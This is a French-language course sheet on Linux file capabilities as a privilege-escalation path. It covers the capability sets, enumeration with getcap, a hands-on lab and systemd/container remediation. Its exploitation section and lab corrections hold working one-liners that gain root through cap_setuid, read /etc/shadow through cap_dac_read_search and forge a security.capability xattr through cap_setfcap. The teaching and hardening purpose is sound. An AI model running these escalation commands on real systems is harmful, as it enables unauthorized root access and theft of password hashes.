# 2.4 — Capabilities : les privilèges découpés

> Fiche du chapitre 2.4 du module [02 — Linux : Privilege Escalation](README.md).
> Plan complet : [README.md#plan](README.md#plan).

## Objectifs opérationnels

À la fin de cette fiche, je dois être capable de :

- inventorier les capabilities d'une machine et distinguer « aucune sortie » de « aucune capability » ;
- décoder les cinq ensembles d'un processus et dire lequel autorise réellement un appel système ;
- trier un binaire capé en trois minutes : paquet, empreinte, usage attendu ;
- obtenir root avec `cap_setuid`, lire un fichier interdit avec `cap_dac_read_search`, et fabriquer
  un binaire capé depuis `cap_setfcap` ;
- écrire la remédiation : borner les capabilities d'un service, pas seulement retirer le bit.

Les sorties de cette fiche sont mesurées sur Debian (noyau 6.8, `libcap` 2.6x), uid 10001, `sudo`
disponible. Les chemins `/opt/privlab24/...` sont ceux du lab en fin de fiche.

## Le mécanisme

### De root à quarante droits nommés

Root, c'est un seul bit dans le noyau : `uid == 0` passe tous les contrôles. Les capabilities
découpent ce bit en droits nommés — `cap_setuid`, `cap_net_raw`, `cap_dac_read_search`… — qu'on
peut accorder à un **fichier**, et que le noyau attache au **processus** au moment de l'`execve()`.

Le fichier porte ses capabilities dans une extension de système de fichiers, `security.capability`.
C'est un attribut, pas un bit de mode : il ne s'affiche pas dans `ls -l`, il survit à un `chmod`, et
il ne se voit qu'avec `getcap`.

```bash
python3 -c "import os; print(os.listxattr('/opt/privlab24/restore'))"
```

```text
['security.capability']
```

### Les cinq ensembles, et celui qui décide

Un processus ne manipule pas une liste de droits mais cinq ensembles, et c'est là que la plupart
des raisonnements faux commencent.

| Ensemble | Question à laquelle il répond |
| --- | --- |
| **Permitted** (`CapPrm`) | quels droits le processus *peut* prendre ? |
| **Effective** (`CapEff`) | quels droits sont *vérifiés* à chaque appel système ? |
| **Inheritable** (`CapInh`) | quels droits peuvent traverser un `exec` vers un enfant ? |
| **Bounding** (`CapBnd`) | plafond : aucun droit hors de cet ensemble ne peut apparaître |
| **Ambient** (`CapAmb`) | droits transmis aux enfants non privilégiés |

Un droit dans *permitted* mais pas dans *effective* ne sert à rien tant que le programme n'appelle
pas `cap_set_proc()`. C'est pour ça que `cap_setuid+p` échoue là où `cap_setuid+ep` réussit, et
c'est une subtilité que beaucoup de writeups passent sous silence.

### Ce que le noyau calcule à l'exec

```mermaid
flowchart LR
    A["fichier<br/>security.capability<br/>cap_setuid=ep"] --> B["execve()"]
    B --> C["CapPrm = droits du fichier"]
    B --> D["CapEff = droits marqués effectifs"]
    C --> E{"appel système<br/>setuid(0)"}
    D --> E
    E -->|"capable(CAP_SETUID) vrai"| F["uid passe à 0"]
    E -->|"droit absent de CapEff"| G["EPERM"]
```

Le noyau ne demande pas « qui es-tu ? » mais « as-tu `CAP_SETUID` dans ton ensemble effectif ? ».
Toute la fiche découle de cette phrase.

### Trois conséquences contre-intuitives

**`cap_setuid` change l'uid, pas le gid.** Après `os.setuid(0)`, `id` affiche `uid=0` et
`gid=10001` : le noyau n'a touché qu'à ce qu'on lui a demandé. Certains contrôles se basent sur le
gid — un groupe privilégié reste donc hors de portée.

**Les capabilities ne traversent pas un `exec` enfant.** Le processus qui les porte les garde, mais
le `sh` qu'il lance repart à zéro. C'est exactement l'inverse de l'uid, qui lui se transmet.

**Un script ne porte pas de capabilities.** `setcap` accepte la commande, `getcap` affiche le
résultat, et le noyau ignore tout à l'exécution — comme pour le bit setuid sur un script. Le piège
est vicieux parce que l'inventaire dit « oui ».

## Énumération manuelle

### 1. Trouver les binaires capés

```bash
sudo getcap -r / 2>/dev/null | sort
```

```text
/opt/privlab24/report cap_dac_read_search=ep
/opt/privlab24/restore cap_setuid=ep
/usr/bin/mtr-packet cap_net_raw=ep
```

Sur cette machine, le scan complet prend quatorze secondes (`time` autour de la commande). Sans
`sudo`, toutes les erreurs de lecture partent dans le vide : on obtient une liste incomplète, et
rien ne le signale. Deux garde-fous :

- `2>/dev/null` masque aussi les permissions refusées — sur un vrai audit, rediriger vers un
  fichier et compter les `Permission denied` ;
- vérifier qu'on voit bien quelque chose avec un témoin : `getcap -v /usr/bin/ping` affiche le
  chemin même sans capability.

### 2. Trier : légitime ou suspect

```bash
dpkg -S /usr/bin/mtr-packet
```

```text
mtr-tiny: /usr/bin/mtr-packet
```

`mtr-packet` a besoin d'ouvrir des sockets bruts : `cap_net_raw` est cohérent avec son usage, et le
paquet le possède. Un binaire hors paquet avec `cap_setuid` est suspect, quel que soit son nom.

| Capability | Usage légitime typique | Signal d'alarme |
| --- | --- | --- |
| `cap_net_raw`, `cap_net_admin` | `ping`, `mtr`, `dumpcap` | sur un binaire hors paquet |
| `cap_setuid`, `cap_setgid` | binaire dédié qui abandonne ses droits | sur un interpréteur |
| `cap_dac_read_search` | sauvegarde qui lit tout | sur `cat`, `tar`, `less` |
| `cap_setfcap` | gestionnaire de paquets | presque jamais |
| `cap_sys_admin` | montages, namespaces | conteneur ou outil de build |

### 3. Lire les ensembles d'un processus

```bash
/opt/privlab24/restore -c 'import time; time.sleep(6)' &
sleep 1
grep -E '^Cap(Prm|Eff)' /proc/$!/status
getpcaps $!
capsh --decode=$(awk '/^CapEff/{print $2}' /proc/$!/status)
```

```text
CapPrm: 0000000000000080
CapEff: 0000000000000080
20403: cap_setuid=ep
0x0000000000000080=cap_setuid
```

Le shell qui a lancé la commande, lui, affiche `198: =` : zéro droit. La différence entre les deux
lignes, c'est le fichier exécuté.

### 4. Les pièges d'inventaire

- **Le script capé.** `setcap cap_setuid+ep script.sh` réussit, `getcap` l'affiche, l'exécution ne
  donne rien.
- **La copie.** `cp` simple perd l'attribut, `cp -a` le conserve. Un déploiement qui copie un binaire
  « en gardant les droits » doit donc préserver les xattrs, sinon il retire silencieusement la
  capability.
- **Le retrait.** `setcap -r` supprime l'attribut ; après un incident, c'est la première commande à
  connaître.
- **Le système de fichiers.** Sans support des xattrs (certains montages réseau), `setcap` échoue —
  et un binaire restauré depuis une archive sans `--xattrs` arrive nu.

## Exploitation pas à pas

### Cas A — `cap_setuid+ep` : root en une ligne

```bash
/opt/privlab24/restore -c 'import os; print("uid", os.getuid(), "euid", os.geteuid()); os.setuid(0); os.system("id")'
```

```text
uid 10001 euid 10001
uid=0(root) gid=10001(openhands) groups=10001(openhands),27(sudo)
```

Deux choses à lire. D'abord, avant l'appel, le processus est un utilisateur normal : la capability
n'est pas encore utilisée. Ensuite, le `id` final sort en root **avec le gid 10001** — le
`os.system()` lance un enfant qui n'a plus de capabilities, mais il hérite de l'uid 0 déjà obtenu.

### Cas A bis — la variante `+p` qui ne marche pas

Copier un binaire en préservant ses attributs (`cp -a`) puis poser `cap_setuid+p` donne un fichier
qui *ressemble* à une piste et qui échoue :

```bash
sudo cp -a /opt/privlab24/restore /tmp/perm-only
sudo setcap cap_setuid+p /tmp/perm-only
sudo getcap /tmp/perm-only
/tmp/perm-only -c 'import os; os.setuid(0); print("root ok")'
```

```text
/tmp/perm-only cap_setuid=p
PermissionError: [Errno 1] Operation not permitted
```

Le droit est bien là, dans l'ensemble *permitted* ; il n'est pas *effectif*. Le programme devrait
appeler `cap_set_proc()` pour le remonter — la plupart des interpréteurs ne le font pas. Sur le
terrain, cette distinction explique une bonne moitié des « capabilities trouvées mais
inexploitables » : avant de conclure à une impasse, lire le suffixe exact, `=p` ou `=ep`.

### Cas B — `cap_dac_read_search+ep` : lire sans être root

```bash
/opt/privlab24/report /etc/shadow | head -2
cat /etc/shadow
```

```text
root:*:20761:0:99999:7:::
daemon:*:20761:0:99999:7:::
cat: /etc/shadow: Permission denied
```

`report` est un `cat`, mais il porte le droit de contourner les contrôles de lecture. La nuance
compte : `cap_dac_read_search` donne lecture et traversée de répertoire ; `cap_dac_override` donne
**écriture** et contourne tous les contrôles DAC. Le second est plus rare, et plus grave : il permet
d'ajouter une clé dans `authorized_keys`.

### Cas C — `cap_setfcap+ep` : se fabriquer un binaire capé

L'idée : un binaire qui porte le droit de poser des capabilities sur des fichiers n'a pas besoin
d'être root lui-même. Premier réflexe, et premier échec :

```bash
/opt/privlab24/agent -c 'import os; os.system("setcap cap_setuid+ep /tmp/lab/target")'
```

```text
unable to set CAP_SETFCAP effective capability: Operation not permitted
```

C'est la deuxième conséquence de la section précédente : `setcap` est un enfant, il n'a pas hérité
des capabilities. Le contournement reste dans le processus, en écrivant l'attribut à la main.

```bash
/opt/privlab24/agent -c "
import os, struct
blob = struct.pack('<IIIII', 0x02000001, 1 << 7, 0, 0, 0)
os.setxattr('/tmp/lab/target', 'security.capability', blob)
"
```

```text
xattr ecrit
/tmp/lab/target cap_setuid=ep
```

La cible est un `python3` ordinaire, qui devient root au prochain lancement. Le blob est la structure
`vfs_cap_data` : révision 2, drapeau « effectif », puis le masque de droits (bit 7 = `CAP_SETUID`).

### Cas D — les capabilities qu'on ne teste pas ici

`cap_sys_admin` (montages, `unshare`), `cap_sys_ptrace` (injection dans un processus root),
`cap_sys_module` (chargement de module), `cap_net_admin` (interception réseau) sont aussi des
escalades, mais elles demandent un noyau ou des privilèges de conteneur que la sandbox de ce cours
n'offre pas. Elles valent leur propre lab sur une VM ; je les cite pour que l'inventaire ne
s'arrête pas aux trois noms faciles.

## Remédiation

**Retirer ce qui ne sert pas.** `setcap -r /chemin/binaire`, puis vérifier avec `getcap -r /`.
Un binaire capé qui a changé de version doit être re-testé : l'attribut survit à une mise à jour
mal faite.

**Borner le service, pas seulement le fichier.** En systemd :

```ini
[Service]
User=app
NoNewPrivileges=yes
CapabilityBoundingSet=CAP_NET_BIND_SERVICE
AmbientCapabilities=
```

`NoNewPrivileges=yes` empêche le processus d'acquérir de nouveaux droits via `exec` — il neutralise
les capabilities de fichier comme les setuid. `CapabilityBoundingSet` fixe le plafond : même si le
binaire porte `cap_setuid`, il ne l'obtiendra pas.

**Ne jamais caper un interpréteur.** `cap_setuid` sur `python`, `perl`, `node` équivaut à root : il
suffit de demander le changement d'uid. La bonne forme est un petit binaire qui fait une action
précise et abandonne immédiatement ses droits.

**Déployer en préservant l'attribut.** Une installation par `cp` simple, `tar` sans `--xattrs` ou
`rsync` sans `-X` retire la capability sans le dire : le service échoue alors avec un `EPERM`
inexplicable, ou — plus grave — un binaire capé arrive nu et le correctif précédent semble avoir
disparu. Vérifier après chaque déploiement : `getcap -r /opt/app`.

**Surveiller l'inventaire.** `getcap -r /` en tâche de conformité, alerting sur toute apparition
hors liste blanche, et `dpkg -S` obligatoire pour tout nouveau binaire capé. L'attribut est
invisible dans `ls`, donc invisible dans la plupart des revues de configuration.

**En conteneur.** `--cap-drop=ALL` puis `--cap-add` du strict nécessaire, et jamais
`--privileged` : une capability accordée à un conteneur est une capability accordée à qui obtient
un shell dedans.

## Lab — quatre binaires capés, un seul root

**But** : trier quatre binaires, obtenir root par le bon, et comprendre pourquoi l'un d'eux échoue
au premier essai.

**Mise en place** — conteneur ou VM jetable, jamais sur la machine hôte : le lab pose des
capabilities root sur des copies de binaires système.

```bash
sudo rm -rf /opt/privlab24
sudo install -d -m 755 /opt/privlab24
sudo install -m 755 "$(readlink -f /usr/bin/python3)" /opt/privlab24/restore
sudo install -m 755 /usr/local/bin/python3.13 /opt/privlab24/agent
sudo install -m 755 /usr/bin/cat /opt/privlab24/report
sudo install -m 755 /usr/bin/true /opt/privlab24/status
sudo setcap cap_setuid+ep /opt/privlab24/restore
sudo setcap cap_setfcap+ep /opt/privlab24/agent
sudo setcap cap_dac_read_search+ep /opt/privlab24/report
sudo getcap -r /opt/privlab24
```

Sur une Debian classique, `readlink -f /usr/bin/python3` pointe vers `python3.11` ou `python3.13` ;
la deuxième ligne copie le binaire réel pour éviter le doublon inutile.

**Questions**

1. Quels binaires portent une capability, et laquelle ? Donne la commande exacte.
2. Lequel donne root directement ? Quel détail de la sortie `id` prouve que ce n'est pas un setuid
   complet ?
3. Lequel lit `/etc/shadow` sans shell, et quelle capability permettrait de l'**écrire** ?
4. `agent` refuse de poser une capability via `os.system()` : explique pourquoi, puis écris le
   contournement.

<details>
<summary>Correction</summary>

**Question 1** — l'inventaire :

```bash
sudo getcap -r /opt/privlab24 | sort
```

```text
/opt/privlab24/agent cap_setfcap=ep
/opt/privlab24/report cap_dac_read_search=ep
/opt/privlab24/restore cap_setuid=ep
```

`status` n'apparaît pas : `getcap` ne liste que ce qui existe, et l'absence de ligne est la réponse.
En cas de doute, `getcap -v /opt/privlab24/status` affiche le chemin sans suffixe.

**Question 2 — `restore` :**

```bash
/opt/privlab24/restore -c 'import os; os.setuid(0); os.system("id")'
```

```text
uid=0(root) gid=10001(openhands) groups=10001(openhands),27(sudo)
```

`uid=0` mais `gid=10001` : la capability n'a accordé que `CAP_SETUID`. Un vrai binaire setuid root
aurait aussi le gid 0.

**Question 3 — `report` :**

```bash
/opt/privlab24/report /etc/shadow | head -2
```

```text
root:*:20761:0:99999:7:::
daemon:*:20761:0:99999:7:::
```

Pour écrire, il faudrait `cap_dac_override` : `cap_dac_read_search` ne couvre que la lecture et la
traversée.

**Question 4 — `agent` :**

```bash
/opt/privlab24/agent -c 'import os; os.system("setcap cap_setuid+ep /tmp/target")'
```

```text
unable to set CAP_SETFCAP effective capability: Operation not permitted
```

`os.system()` passe par `/bin/sh` : l'enfant repart avec un ensemble effectif vide. Il faut écrire
l'attribut depuis le processus qui porte la capability.

```bash
cp /usr/local/bin/python3.13 /tmp/target
/opt/privlab24/agent -c "
import os, struct
os.setxattr('/tmp/target', 'security.capability', struct.pack('<IIIII', 0x02000001, 1 << 7, 0, 0, 0))
"
sudo getcap /tmp/target
/tmp/target -c 'import os; os.setuid(0); os.system("id")'
```

```text
/tmp/target cap_setuid=ep
uid=0(root) gid=10001(openhands) groups=10001(openhands),27(sudo)
```

**Nettoyage** (le binaire capé doit disparaître, il est root) :

```bash
sudo rm -rf /opt/privlab24 /tmp/target
```

</details>

## Ce qu'il faut retenir

Une capability de fichier est une entrée `security.capability` invisible dans `ls`, lue par le noyau
à l'`exec` et vérifiée à chaque appel système depuis l'ensemble **effectif**. Elle ne donne pas root
en bloc : `cap_setuid` laisse le gid, `cap_dac_read_search` ne fait que lire. Trier avant
d'exploiter — paquet, usage attendu, interpréteur ou non — et se méfier des scripts, qui affichent
une capability que le noyau ignore.
